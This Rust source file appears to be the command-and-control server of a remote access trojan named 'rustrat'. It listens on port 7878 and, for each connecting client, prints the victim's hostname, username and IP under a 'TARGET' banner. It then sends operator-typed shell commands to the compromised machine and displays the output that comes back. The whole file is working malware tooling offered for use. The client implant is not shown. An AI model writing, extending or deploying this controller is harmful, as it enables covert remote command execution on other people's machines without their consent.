use tokio::{
    io::{AsyncBufReadExt, AsyncWriteExt, BufReader},
    net::{TcpListener, TcpStream},
    sync::mpsc,
};
use std::error::Error;
use std::io::{self, Write};
use rustrat::{ClientInfo, CommandOutput};

#[tokio::main]
async fn main() -> Result<(), Box<dyn Error>> {
    let listener = TcpListener::bind("0.0.0.0:7878").await?;
    println!("[!] Server listening on port 7878...");

    loop {
        let (stream, addr) = listener.accept().await?;
        println!("[+] New client connected from {}", addr);

        tokio::spawn(async move {
            if let Err(e) = handle_client(stream).await {
                eprintln!("[X] Error handling client: {:?}", e);
            }
        });
    }
}

async fn handle_client(mut stream: TcpStream) -> Result<(), Box<dyn Error>> {
    let (reader, mut writer) = stream.split();
    let mut reader = BufReader::new(reader);

    let mut client_info_json = String::new();
    reader.read_line(&mut client_info_json).await?;
    let client_info: ClientInfo = serde_json::from_str(&client_info_json)?;
    println!("------------TARGET-----------");
    println!("HOSTNAME : {:?}", client_info.hostname);
    println!("USER : {:?}", client_info.username);
    println!("IP ADDRESS : {:?}", client_info.ip);
    println!("-----------------------------");

    let (tx, mut rx) = mpsc::channel::<String>(1);

    tokio::task::spawn_blocking(move || {
        let stdin = io::stdin();
        loop {
            print!("[+] Command to send > ");
            io::stdout().flush().unwrap();
            let mut input = String::new();
            if stdin.read_line(&mut input).is_ok() {
                let _ = tx.blocking_send(input.trim().to_string());
            }
        }
    });

    loop {
        if let Some(cmd) = rx.recv().await {
            writer.write_all(cmd.as_bytes()).await?;
            writer.write_all(b"\n").await?;

            let mut result = String::new();
            reader.read_line(&mut result).await?;
            if result.trim().is_empty() {
                continue;
            }

            match serde_json::from_str::<CommandOutput>(&result) {
                Ok(output) => {
                    println!("[+] Command Output:");
                    if !output.stdout.is_empty() {
                        println!("STDOUT:\n{}", output.stdout);
                    }
                    if !output.stderr.is_empty() {
                        println!("STDERR:\n{}", output.stderr);
                    }
                    if let Some(status) = output.exit_status {
                        println!("Exit Status: {}", status);
                    }
                    if let Some(error) = output.error {
                        println!("Error: {}", error);
                    }
                }
                Err(e) => println!("[X] Failed to parse command output: {}", e),
            }
        }
    }
}